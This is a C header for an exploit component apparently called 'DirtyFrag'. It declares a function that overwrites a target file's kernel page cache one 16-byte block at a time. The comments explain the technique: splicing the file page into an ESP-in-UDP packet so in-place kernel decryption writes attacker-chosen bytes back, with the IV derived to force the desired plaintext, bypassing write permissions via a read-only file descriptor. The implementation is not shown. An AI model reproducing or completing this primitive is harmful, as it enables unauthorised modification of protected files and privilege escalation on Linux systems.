/*
 * Attach a file's page-cache page to a UDP skb and send it—the core DirtyFrag operation.
 *
 * Packet layout (RFC 4303 + RFC 3948 ESP-in-UDP):
 *     [ SPI(4) | Seq(4) | IV(16) | ciphertext(16) | ICV(icv_len) ]
 *                                   ^^^^^^^^ This segment is the **file page cache itself**,
 * attached directly from the file to the pipe with splice(2), without any userspace buffer.
 * This makes the skb's frag point to the page-cache page, so in-place kernel decryption
 * writes the result back to the file.
 * With memcpy/sendmsg, the kernel would operate only on a payload copy, leaving every
 * page-cache byte unchanged (which is why this chain was disproved on S9280; see FEASIBILITY_VERDICT.md).
 *
 * The caller derives IV as `IV = AES_DEC(key, C_old) XOR C_new`, so the decrypted result
 * exactly matches the content to be written.
 */
#ifndef DFR_SPLICE_H
#define DFR_SPLICE_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

/**
 * Rewrite the target file's page cache using one 16-byte block.
 *
 * @param udp_fd    UDP socket connected to the encapsulation port
 * @param file_fd   Target file fd (read-only is sufficient; the primitive bypasses write permissions)
 * @param offset    File offset (must be 16-byte aligned)
 * @param spi       SPI matching the installed SA
 * @param seq       ESP sequence number
 * @param aes_key   AES-256 key (32 bytes, matching the SA's cbc(aes))
 * @param auth_key  HMAC key (matching the SA's hmac(sha256))
 * @param auth_key_len Authentication key length (bytes)
 * @param icv_len   Number of ICV bytes appended to the packet (must equal the SA's authsize)
 * @param desired   Desired 16-byte content to write
 * @return 0 on success; negative -errno (or -EIO if the splice length is incorrect)
 */
int dfr_write_block16(int udp_fd, int file_fd, off_t offset,
                      uint32_t spi, uint32_t seq,
                      const uint8_t aes_key[32],
                      const uint8_t *auth_key, size_t auth_key_len,
                      int icv_len,
                      const uint8_t desired[16]);

#endif /* DFR_SPLICE_H */
